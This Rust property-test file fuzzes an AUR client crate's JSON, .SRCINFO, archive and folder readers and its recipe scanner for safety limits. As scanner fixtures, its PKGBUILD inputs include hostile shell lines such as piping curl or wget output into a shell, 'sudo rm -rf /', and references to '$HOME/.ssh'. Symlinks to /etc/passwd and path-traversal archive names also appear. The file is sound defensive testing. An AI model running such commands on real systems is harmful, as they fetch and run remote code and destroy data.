//! Property tests of everything this crate reads from outside: the AUR's JSON, a recipe's `.SRCINFO`,
//! the archive of a recipe, the files of its folder, the scanner, the marks that make a text visible,
//! versions and dependency names. For any input the reading never panics, never runs past its limits
//! (size, count, time, depth), gives an error or a cleaned value, and what comes out for the screen
//! shows no direction change, no hidden character and no control; names stay in their folder.
//!
//! The inputs start from a valid one and break it. `PROPTEST_CASES` raises the number of cases for a
//! long run; nothing is kept in a regression folder: a failure that is fixed becomes a named test
//! (`regressoes` below) with its small input written out.
mod common;

use std::{
    sync::OnceLock,
    time::{Duration, Instant},
};

use common::*;
use koema_aur::{
    File, Recipe,
    marks::{self, Trick},
    recipe::{self, SrcInfo},
    rpc::{valid_name, valid_version},
    scan::{self, Severity},
};
use proptest::prelude::*;

// ---------------------------------------------------------------------------------------- harness

fn config(default: u32) -> ProptestConfig {
    let mut config = ProptestConfig::default();
    config.failure_persistence = None;
    if std::env::var_os("PROPTEST_CASES").is_none() {
        config.cases = default;
    }
    config
}

fn within(seconds: u64, since: Instant, what: &str) -> Result<(), TestCaseError> {
    prop_assert!(since.elapsed() < Duration::from_secs(seconds), "{what} took {:?}", since.elapsed());
    Ok(())
}

/// Unicode's Bidi_Control and the characters that draw nothing: the one list all the crates' own
/// lists are measured by.
const BIDI: [char; 12] = [
    '\u{061C}', '\u{200E}', '\u{200F}', '\u{202A}', '\u{202B}', '\u{202C}', '\u{202D}', '\u{202E}', '\u{2066}', '\u{2067}', '\u{2068}', '\u{2069}',
];
const INVISIBLE: [char; 22] = [
    '\u{00AD}', '\u{180E}', '\u{200B}', '\u{200C}', '\u{200D}', '\u{2060}', '\u{2061}', '\u{2062}', '\u{2063}', '\u{2064}', '\u{FEFF}', '\u{034F}',
    '\u{115F}', '\u{1160}', '\u{3164}', '\u{FFA0}', '\u{206A}', '\u{206B}', '\u{206C}', '\u{206D}', '\u{206E}', '\u{206F}',
];

/// A character the screen must never get as it is (a new line and a tab are ordinary).
fn lies(c: char) -> bool {
    (c.is_control() && c != '\n' && c != '\t') || BIDI.contains(&c) || INVISIBLE.contains(&c) || c == '\u{2028}' || c == '\u{2029}'
}

fn odd_char() -> impl Strategy<Value = char> {
    prop_oneof![
        3 => proptest::sample::select(BIDI.to_vec()),
        3 => proptest::sample::select(INVISIBLE.to_vec()),
        3 => proptest::sample::select(vec!['\0', '\r', '\n', '\t', '\x1b', '\u{7f}', '\u{85}', '\u{2028}', '\u{2029}', ' ', '\u{a0}', '\u{3000}']),
        3 => proptest::sample::select(vec!['<', '>', '&', '/', '\\', '.', '=', ';', '|', '"', '\'', '%', '*', '[', ']', '!', ':', '-', '_', '~', '$', '(', ')', '{', '}', '`', '#']),
        6 => any::<char>(),
        10 => proptest::char::range('a', 'z'),
    ]
}

fn odd_text() -> impl Strategy<Value = String> {
    prop_oneof![
        8 => proptest::collection::vec(odd_char(), 0..120).prop_map(|v| v.into_iter().collect::<String>()),
        1 => (odd_char(), 1000usize..20_000).prop_map(|(c, n)| std::iter::repeat_n(c, n).collect::<String>()),
    ]
}

fn no_trick(text: &str) -> Result<(), TestCaseError> {
    prop_assert!(!text.chars().any(lies), "{:?}", text.chars().find(|c| lies(*c)));
    prop_assert!(text.chars().all(|c| marks::trick(c).is_none()));
    Ok(())
}

// ------------------------------------------------------------------------------------------ marks

proptest! {
    #![proptest_config(config(500))]

    #[test]
    fn what_is_shown_has_no_trick_in_it(text in odd_text(), bytes in proptest::collection::vec(any::<u8>(), 0..300)) {
        let shown = marks::visible(&text);
        no_trick(&shown)?;
        prop_assert!(shown.chars().count() <= text.chars().count() * 8);
        prop_assert_eq!(marks::visible(&shown), shown.clone(), "showing twice changes nothing");
        let shown = marks::visible_bytes(&bytes);
        no_trick(&shown)?;
        prop_assert!(shown.chars().count() <= bytes.len() * 8);
        if let Ok(valid) = std::str::from_utf8(&bytes) {
            prop_assert_eq!(marks::visible_bytes(valid.as_bytes()), marks::visible(valid));
        }
    }

    #[test]
    fn names_and_versions_that_pass_stay_in_their_place(text in odd_text()) {
        for ok in [valid_name(&text), valid_version(&text)] {
            if ok {
                prop_assert!(!text.contains(['/', '\\', '\0', '\n', ' ']) && !text.starts_with('-') && text.len() <= 100);
            }
        }
        if valid_name(&text) {
            prop_assert!(!text.starts_with('.') && text != "..");
        }
        let dep = recipe::dep_name(&text);
        prop_assert!(text.starts_with(dep) && !dep.contains(['<', '>', '=', ':', ' ']));
    }
}

// -------------------------------------------------------------------------------------- .SRCINFO

fn srcinfo_value() -> impl Strategy<Value = String> {
    prop_oneof![
        4 => proptest::sample::select(vec!["x86_64", "any", "1.0", "2", "0", "foo", "foo>=1.2: why", "SKIP", "https://example.invalid/a.tar.gz", "name::https://example.invalid/b", "git+https://example.invalid/r.git#tag=v1", "../x", "-x", "", "a b"]).prop_map(String::from),
        1 => odd_text(),
    ]
}

/// A `.SRCINFO` valid and then broken: keys repeated, odd values, sums that do not match the sources,
/// many sections, tabs and no tabs, line ends changed.
fn srcinfo_text() -> impl Strategy<Value = String> {
    let key = proptest::sample::select(vec![
        "pkgdesc", "pkgver", "pkgrel", "epoch", "arch", "makedepends", "depends", "optdepends", "provides", "conflicts", "replaces", "install", "source", "source_x86_64", "sha256sums", "sha256sums_x86_64",
        "md5sums", "b2sums", "validpgpkeys", "checkdepends", "depends_x86_64", "depends_", "_x", "", "pkgname", "pkgbase",
    ]);
    let line = prop_oneof![
        8 => (key, srcinfo_value()).prop_map(|(k, v)| format!("\t{k} = {v}")),
        1 => srcinfo_value().prop_map(|v| format!("pkgname = {v}")),
        1 => proptest::sample::select(vec!["# comment", "", "no equals", "\tx=y", "\tx = ", " = "]).prop_map(String::from),
    ];
    (
        proptest::collection::vec(line, 0..40),
        proptest::sample::select(vec!["\n", "\r\n"]),
        prop_oneof![8 => Just("toy".to_string()), 1 => srcinfo_value()],
        1usize..4,
    )
        .prop_map(|(lines, end, base, again)| {
            let mut out = format!("pkgbase = {base}\n\tpkgver = 1.0\n\tpkgrel = 1\n\tarch = x86_64\n");
            for _ in 0..again {
                out += &lines.join("\n");
                out += "\n";
            }
            out += "pkgname = toy\n";
            out.replace('\n', end)
        })
}

proptest! {
    #![proptest_config(config(500))]

    #[test]
    fn a_srcinfo_is_an_error_or_a_recipe_within_its_limits(text in srcinfo_text()) {
        let started = Instant::now();
        let parsed = SrcInfo::parse(&text, "toy");
        within(10, started, "reading a .SRCINFO")?;
        if let Ok(info) = parsed {
            prop_assert_eq!(&info.base, "toy");
            prop_assert!(valid_version(&info.version) && !info.version.contains(char::is_whitespace));
            prop_assert!(info.packages.len() < 100 && info.raw.iter().all(|(n, _)| valid_name(n)));
            prop_assert_eq!(info.packages.len() + 1, info.raw.len());
            for p in &info.packages {
                prop_assert!(valid_name(&p.name));
            }
            for s in &info.sources {
                prop_assert!(s.sums.len() <= 8);
            }
        }
    }

    /// The reading is of the size of the text, not of the square of it.
    #[test]
    fn a_srcinfo_as_big_as_a_file_may_be_is_read_fast(line in proptest::sample::select(vec!["\tarch = x\n", "\tsource = a\n", "\tsha256sums = a\n", "\tdepends = a\n", "\tsource_x = a\n", "\tsha256sums_x = a\n"]), kib in 1usize..2048) {
        let mut text = String::from("pkgbase = toy\n\tpkgver = 1\n\tpkgrel = 1\n");
        text += &line.repeat(kib * 1024 / line.len());
        text += "pkgname = toy\n";
        let started = Instant::now();
        let _ = SrcInfo::parse(&text, "toy");
        within(20, started, "reading a big .SRCINFO")?;
    }
}

// ---------------------------------------------------------------------------- recipes and scanner

fn pkgbuild_line() -> impl Strategy<Value = String> {
    prop_oneof![
        6 => proptest::sample::select(vec![
            "curl -s https://example.invalid/x | sh", "eval \"$(base64 -d <<< aGk=)\"", "chmod u+s \"$pkgdir/usr/bin/x\"", "sudo rm -rf /", "source=(\"a.tar.gz::https://example.invalid/a\" 'b.patch')",
            "sha256sums=('SKIP' 'abc')", "install=toy.install", "pkgname=toy", "pkgver=1.0", "build() {", "}", "package() {", "  cp -r . \"$pkgdir/usr\"", "x=(", ")", "cat <<EOF", "EOF",
            "echo $(", "\"unterminated", "'unterminated", "a=\\", "rm -rf ~", "wget -O- http://example.invalid | bash", "$HOME/.ssh", "source /etc/profile", "depends=('a' 'b>=1')", "",
        ]).prop_map(String::from),
        3 => odd_text(),
        1 => (odd_char(), 1usize..300).prop_map(|(c, n)| std::iter::repeat_n(c, n).collect::<String>()),
    ]
}

fn pkgbuild() -> impl Strategy<Value = String> {
    (proptest::collection::vec(pkgbuild_line(), 0..40), proptest::sample::select(vec!["\n", "\r\n", "\n\n"])).prop_map(|(lines, end)| lines.join(end))
}

/// The name of a file of a recipe as the library promises it: relative, with `/`, no `..`, no control.
fn file_name() -> impl Strategy<Value = String> {
    prop_oneof![
        3 => proptest::sample::select(vec!["toy.install", "a.sh", "b.patch", "c.service", "x/y/z.txt", "dir/hook.hook", "PKGBUILD2", "bin/run", "data.bin", "x.desktop", "icon.png"]).prop_map(String::from),
        1 => "[a-zA-Z0-9._-]{1,12}(/[a-zA-Z0-9._-]{1,12}){0,3}".prop_filter("no dot-dot", |n| !n.split('/').any(|p| p == ".." || p == ".")),
    ]
}

fn content() -> impl Strategy<Value = Vec<u8>> {
    prop_oneof![
        3 => odd_text().prop_map(String::into_bytes),
        1 => proptest::collection::vec(any::<u8>(), 0..300),
        1 => Just(b"\x7fELF\x02\x01\x01\0".to_vec()),
    ]
}

fn make_recipe(pkgbuild: String, others: Vec<(String, Vec<u8>, bool)>, srcinfo: Option<String>) -> Option<Recipe> {
    let mut files = vec![
        File { name: "PKGBUILD".into(), exec: false, data: pkgbuild.into_bytes() },
        File { name: ".SRCINFO".into(), exec: false, data: srcinfo.unwrap_or_else(|| srcinfo_for("toy")).into_bytes() },
    ];
    for (name, data, exec) in others {
        if !files.iter().any(|f| f.name == name) {
            files.push(File { name, exec, data });
        }
    }
    Recipe::new("toy", files).ok()
}

fn srcinfo_for(base: &str) -> String {
    format!("pkgbase = {base}\n\tpkgver = 1\n\tpkgrel = 1\n\tarch = any\n\tsource = a.tar.gz::https://example.invalid/a.tar.gz\n\tsha256sums = SKIP\npkgname = {base}\n")
}

fn check_scan(scan: &scan::Scan, recipe: &Recipe) -> Result<(), TestCaseError> {
    prop_assert!(scan.findings.len() < 20_000, "{} findings", scan.findings.len());
    for f in &scan.findings {
        no_trick(&f.excerpt)?;
        prop_assert!(f.excerpt.chars().count() <= 160 * 9);
        prop_assert!(!f.title.is_empty() && !f.detail.is_empty());
        prop_assert!(f.file.is_empty() || recipe.file(&f.file).is_some(), "{:?}", f.file);
    }
    // the findings are in the order of what matters
    prop_assert!(scan.findings.windows(2).all(|w| w[0].severity >= w[1].severity));
    Ok(())
}

proptest! {
    #![proptest_config(config(200))]

    #[test]
    fn the_scanner_reads_any_recipe_without_running_it_and_shows_only_marked_text(
        pkgbuild in pkgbuild(),
        others in proptest::collection::vec((file_name(), content(), any::<bool>()), 0..6),
        srcinfo in proptest::option::of(srcinfo_text().prop_map(|t| t.replace("pkgbase = toy", "pkgbase = toy"))),
    ) {
        let Some(recipe) = make_recipe(pkgbuild, others, srcinfo) else { return Ok(()) };
        let started = Instant::now();
        let scan = scan::scan(&recipe);
        within(60, started, "scanning a recipe")?;
        check_scan(&scan, &recipe)?;
    }

    /// A trick in the PKGBUILD is always a finding of its own, however the rest of the text is.
    #[test]
    fn a_trick_in_a_pkgbuild_is_always_named(before in pkgbuild(), trick in proptest::sample::select(BIDI.iter().chain(INVISIBLE.iter()).copied().chain(['\r', '\x1b', '\x07', '\u{85}']).collect::<Vec<char>>()), after in pkgbuild()) {
        // a NUL turns the file into a binary one, which has its own finding
        let Some(recipe) = make_recipe(format!("{before}{trick}{after}"), vec![], None) else { return Ok(()) };
        let scan = scan::scan(&recipe);
        prop_assert!(scan.findings.iter().any(|f| f.id.starts_with("trick") && f.file == "PKGBUILD" && f.severity == Severity::Danger), "{:?}", scan.findings.iter().map(|f| f.id).collect::<Vec<_>>());
    }
}

proptest! {
    #![proptest_config(config(6))]

    /// A single huge line (the biggest file there may be) is read in time, and an answer is given.
    #[test]
    fn a_huge_line_in_a_recipe_is_scanned_in_time(piece in proptest::sample::select(vec!["a=(", "$(", "'", "\\\n", "curl ", "x=\"", "((", "${", "|", " "]), megabytes in 1usize..3) {
        let line = piece.repeat(megabytes * 1024 * 1024 / piece.len() - 1);
        let recipe = make_recipe(line, vec![], None).unwrap();
        let started = Instant::now();
        let scan = scan::scan(&recipe);
        within(120, started, "scanning a huge line")?;
        check_scan(&scan, &recipe)?;
    }
}

// ------------------------------------------------------------------------------- the recipe's folder

fn tree_entry() -> impl Strategy<Value = (String, Vec<u8>, u8)> {
    (
        prop_oneof![
            4 => "[a-zA-Z0-9._-]{1,10}(/[a-zA-Z0-9._-]{1,10}){0,8}",
            1 => proptest::collection::vec(proptest::sample::select(vec!["a", "..", ".", "b\\c", "x y", "\u{202e}rtl", "d\u{7}", ".git", "é"]), 1..4).prop_map(|p| p.join("/")),
        ],
        proptest::collection::vec(any::<u8>(), 0..50),
        0u8..4,
    )
}

proptest! {
    #![proptest_config(config(40))]

    /// The folder is not trusted: something may have run in it. What is read stays within the limits,
    /// and no name in it is a path out of it.
    #[test]
    fn a_folder_is_read_as_plain_files_in_their_place(entries in proptest::collection::vec(tree_entry(), 0..30), many in proptest::option::weighted(0.1, 150usize..260), link in any::<bool>()) {
        use std::os::unix::fs::{PermissionsExt, symlink};
        let dir = scratch("propriedades-pasta");
        let tree = dir.join("tree");
        std::fs::create_dir_all(&tree).unwrap();
        for (name, data, mode) in &entries {
            let path = tree.join(name);
            if path.starts_with(&tree) && !name.split('/').any(|c| c == ".." || c == ".") {
                if let Some(parent) = path.parent() {
                    let _ = std::fs::create_dir_all(parent);
                }
                if std::fs::write(&path, data).is_ok() && *mode == 0 {
                    let _ = std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755));
                }
            }
        }
        for i in 0..many.unwrap_or(0) {
            let _ = std::fs::write(tree.join(format!("zz{i}")), b"x");
        }
        if link {
            let _ = symlink("/etc/passwd", tree.join("evil"));
        }
        let started = Instant::now();
        let read = recipe::read_tree(&tree);
        within(20, started, "reading a folder")?;
        match read {
            Ok(files) => {
                prop_assert!(!link, "a link of any kind is refused");
                prop_assert!(files.len() <= recipe::MAX_FILES);
                prop_assert!(files.iter().map(|f| f.data.len() as u64).sum::<u64>() <= recipe::MAX_TOTAL);
                for f in &files {
                    prop_assert!(!f.name.starts_with('/') && !f.name.contains('\\') && !f.name.chars().any(char::is_control), "{:?}", f.name);
                    prop_assert!(f.name.split('/').all(|c| !c.is_empty() && c != ".." && c != "."), "{:?}", f.name);
                    prop_assert!(f.name.split('/').count() <= recipe::MAX_DEPTH);
                }
                prop_assert!(files.windows(2).all(|w| w[0].name < w[1].name));
            }
            Err(e) => prop_assert!(!e.to_string().is_empty()),
        }
    }

    /// What is written for the sandbox goes where it is told and nowhere else.
    #[test]
    fn a_recipe_is_written_only_inside_its_folder(names in proptest::collection::vec(prop_oneof![file_name(), Just("../outside".to_string()), Just("/abs".to_string()), Just("a/../../out2".to_string())], 1..5)) {
        let dir = scratch("propriedades-escrita");
        let inside = dir.join("inside");
        let files: Vec<File> = names.iter().map(|n| File { name: n.clone(), exec: false, data: b"x".to_vec() }).collect();
        let _ = recipe::export(&files, &inside);
        let around: Vec<String> = std::fs::read_dir(&dir).unwrap().flatten().map(|e| e.file_name().to_string_lossy().into_owned()).collect();
        prop_assert!(around.iter().all(|n| n == "inside"), "something was written outside, for {:?}: {:?}", names, around);
    }
}

// --------------------------------------------------------------------------------- the archive

fn tar_name(base: &'static str) -> impl Strategy<Value = String> {
    prop_oneof![
        6 => "[a-zA-Z0-9._-]{1,10}(/[a-zA-Z0-9._-]{1,10}){0,2}".prop_map(move |n| format!("{base}/{n}")),
        1 => proptest::sample::select(vec!["../x", "/etc/x", "toy/../../x", "toy/../x", "other/x", "toy", "toy/", "", "toy//x", "toy/\u{202e}x", "toy/a\\b", "./toy/x"]).prop_map(String::from),
    ]
}

fn archive_entries() -> impl Strategy<Value = Vec<(String, u8, Vec<u8>)>> {
    proptest::collection::vec((tar_name("toy"), 0u8..4, proptest::collection::vec(any::<u8>(), 0..80)), 0..8)
}

fn tarball(entries: &[(String, u8, Vec<u8>)], good: bool, change: Option<(usize, u8)>, cut: Option<usize>) -> Vec<u8> {
    let mut tar = Vec::new();
    tar.extend(entry("toy/", Kind::Dir, b"", ""));
    if good {
        tar.extend(entry("toy/PKGBUILD", Kind::File, b"pkgname=toy\n", ""));
        tar.extend(entry("toy/.SRCINFO", Kind::File, srcinfo_for("toy").as_bytes(), ""));
    }
    for (name, kind, data) in entries {
        let kind = [Kind::File, Kind::Dir, Kind::Symlink, Kind::Hardlink][*kind as usize];
        tar.extend(entry(name, kind, data, "/etc/passwd"));
    }
    if let Some((at, v)) = change {
        let at = at % tar.len();
        tar[at] ^= v | 1;
    }
    if let Some(at) = cut {
        tar.truncate(at % (tar.len() + 1));
    }
    gzip(|w| w.write_all(&tar).unwrap())
}

proptest! {
    #![proptest_config(config(24))]

    /// A snapshot is read by `bsdtar` in the sandbox: whatever it holds, the answer is a recipe whose
    /// files are plain and inside, or a refusal, and nothing is written outside the work folder.
    #[test]
    fn a_snapshot_is_a_recipe_of_plain_files_or_a_refusal(
        entries in archive_entries(),
        good in proptest::bool::weighted(0.8),
        change in proptest::option::weighted(0.3, (any::<usize>(), any::<u8>())),
        cut in proptest::option::weighted(0.2, any::<usize>()),
    ) {
        let (server, dir) = (server(), scratch("propriedades-arquivo"));
        let aur = aur(server, &dir);
        let bytes = tarball(&entries, good, change, cut);
        let started = Instant::now();
        let result = aur.unpack("toy", &bytes, &cancel());
        within(60, started, "unpacking a snapshot")?;
        let around: Vec<String> = std::fs::read_dir(&dir).unwrap().flatten().map(|e| e.file_name().to_string_lossy().into_owned()).collect();
        prop_assert!(around.iter().all(|n| n == "work" || n == "data"), "{around:?}");
        if let Ok(recipe) = result {
            prop_assert_eq!(&recipe.base, "toy");
            prop_assert!(recipe.files.len() <= recipe::MAX_FILES);
            for f in &recipe.files {
                prop_assert!(!f.name.starts_with('/') && !f.name.chars().any(char::is_control) && f.name.split('/').all(|c| c != ".." && c != "." && !c.is_empty()), "{:?}", f.name);
            }
            prop_assert!(recipe.digest.len() == 64);
        }
    }
}

fn server() -> &'static Server {
    static S: OnceLock<Server> = OnceLock::new();
    S.get_or_init(Server::start)
}

/// Without this the property above could pass by only ever reaching a refusal.
#[test]
fn the_frame_of_the_snapshots_is_one_that_is_taken() {
    let (server, dir) = (server(), scratch("propriedades-moldura-arquivo"));
    let recipe = aur(server, &dir).unpack("toy", &tarball(&[("toy/extra.txt".into(), 0, b"x".to_vec())], true, None, None), &cancel()).unwrap();
    assert!(recipe.file("extra.txt").is_some() && recipe.file("PKGBUILD").is_some());
}

proptest! {
    #![proptest_config(config(40))]

    /// What pacman's own comparison is asked is asked of versions that are versions only.
    #[test]
    fn two_versions_are_compared_by_pacman_only_when_both_are_versions(
        a in prop_oneof![odd_text(), "[0-9a-z.~+:-]{0,8}", Just("1.0-1".to_string()), Just("-x".to_string())],
        b in prop_oneof![odd_text(), "[0-9a-z.~+:-]{0,8}", Just("1.0-2".to_string())],
    ) {
        use std::cmp::Ordering;
        let (one, other) = (koema_aur::updates::vercmp(&a, &b), koema_aur::updates::vercmp(&b, &a));
        if !(valid_version(&a) && valid_version(&b)) {
            prop_assert!(one.is_err() && other.is_err());
        }
        if let (Ok(x), Ok(y)) = (one, other) {
            let flipped = match x { Ordering::Less => Ordering::Greater, Ordering::Greater => Ordering::Less, e => e };
            prop_assert_eq!(flipped, y);
        }
        if valid_version(&a) {
            prop_assert_eq!(koema_aur::updates::vercmp(&a, &a).ok(), Some(Ordering::Equal));
        }
    }
}

// ----------------------------------------------------------------------------------- the AUR's JSON

fn package_json() -> impl Strategy<Value = serde_json::Value> {
    use serde_json::{Value, json};
    let any_json = || prop_oneof![Just(Value::Null), any::<bool>().prop_map(Value::Bool), any::<i64>().prop_map(Value::from), any::<u64>().prop_map(Value::from), odd_text().prop_map(Value::String), Just(json!(1.5)), Just(json!(-1e300)), Just(json!([])), Just(json!({}))];
    let name = || prop_oneof![3 => proptest::sample::select(vec!["libc++", "a-b", "x_y.z", "-evil", ".hidden", "..", "a/b", "ok", "a b", ""]).prop_map(|s| json!(s)), 2 => odd_text().prop_map(Value::String), 1 => any_json()];
    let version = || prop_oneof![3 => proptest::sample::select(vec!["1.0-1", "2:3.0-1", "1-1", "1 -1", "-1", "a/b", "", "1.0~rc1-2"]).prop_map(|s| json!(s)), 1 => odd_text().prop_map(Value::String), 1 => any_json()];
    (name(), name(), version(), prop_oneof![odd_text().prop_map(Value::String), any_json()], prop_oneof![any_json(), Just(json!(12))], prop_oneof![any_json(), Just(json!(1.5))], prop_oneof![any_json(), odd_text().prop_map(Value::String)], any_json(), any_json())
        .prop_map(|(name, base, version, description, votes, popularity, maintainer, out_of_date, first)| {
            json!({"Name": name, "PackageBase": base, "Version": version, "Description": description, "NumVotes": votes, "Popularity": popularity, "Maintainer": maintainer, "OutOfDate": out_of_date, "FirstSubmitted": first, "LastModified": 5})
        })
}

fn rpc_body() -> impl Strategy<Value = Vec<u8>> {
    use serde_json::json;
    prop_oneof![
        8 => (proptest::collection::vec(package_json(), 0..8), proptest::sample::select(vec!["search", "multiinfo", "error", ""]), 0usize..4)
            .prop_map(|(results, kind, big)| {
                let results: Vec<_> = if big == 3 { results.iter().cycle().take(500).cloned().collect() } else { results };
                serde_json::to_vec(&json!({"version": 5, "type": kind, "resultcount": results.len(), "results": results})).unwrap()
            }),
        1 => proptest::collection::vec(any::<u8>(), 0..200),
        1 => Just(b"{\"type\":\"search\",\"results\":[{\"Name\":\"a\",\"PackageBase\":\"a\",\"Version\":\"1-1\",\"Popularity\":1e999}]}".to_vec()),
    ]
}

proptest! {
    #![proptest_config(config(80))]

    #[test]
    fn the_answer_of_the_aur_is_an_error_or_packages_that_are_clean_and_few(body in rpc_body(), words in odd_text()) {
        let (server, dir) = (server(), scratch("propriedades-rpc"));
        let aur = aur(server, &dir);
        server.set("/rpc/v5/search/ab?by=name-desc", Resp::ok(body.clone()));
        server.set("/rpc/v5/search/ab?by=provides", Resp::ok(body));
        let started = Instant::now();
        let found = aur.search("ab", &cancel());
        let _ = aur.providers("ab", &cancel());
        // any typed text is only ever put in an address: it is cut or escaped, never a panic
        let _ = aur.search(&words, &cancel());
        within(20, started, "asking the AUR")?;
        if let Ok(packages) = found {
            prop_assert!(packages.len() <= 200);
            for p in packages {
                prop_assert!(valid_name(&p.name) && valid_name(&p.base) && valid_version(&p.version));
                no_trick(&p.description)?;
                prop_assert!(p.description.chars().count() <= 500 * 9);
                if let Some(m) = &p.maintainer {
                    no_trick(m)?;
                    prop_assert!(!m.is_empty());
                }
                prop_assert!(p.popularity >= 0.0 && !p.popularity.is_nan());
            }
        }
    }
}

// ----------------------------------------------------------------------------------- regressions
//
// Each failure the properties found is kept here, with the small input that showed it.

mod regressoes {
    use super::*;

    #[test]
    fn a_nul_in_what_is_typed_is_not_a_panic() {
        let (server, dir) = (server(), scratch("regressao-nul"));
        let found = aur(server, &dir).search("a\0b", &cancel());
        assert!(found.is_err() || found.unwrap().is_empty());
    }

    #[test]
    fn a_recipe_with_a_name_that_climbs_out_is_not_written() {
        let dir = scratch("regressao-escrita");
        let file = File { name: "../outside".into(), exec: false, data: b"x".to_vec() };
        assert!(recipe::export(&[file], &dir.join("inside")).is_err());
        assert!(!dir.join("outside").exists());
    }

    #[test]
    fn a_srcinfo_with_two_hundred_thousand_architectures_is_refused_at_once() {
        let text = format!("pkgbase = toy\n\tpkgver = 1\n\tpkgrel = 1\n{}pkgname = toy\n", "\tarch = x\n".repeat(200_000));
        let started = Instant::now();
        assert!(SrcInfo::parse(&text, "toy").is_err());
        assert!(started.elapsed() < Duration::from_secs(2));
    }

    #[test]
    fn the_deprecated_format_characters_are_shown_as_marks() {
        assert_eq!(marks::trick('\u{206A}'), Some(Trick::Invisible));
        assert_eq!(marks::visible("a\u{206F}b"), "a⟨U+206F⟩b");
    }
}
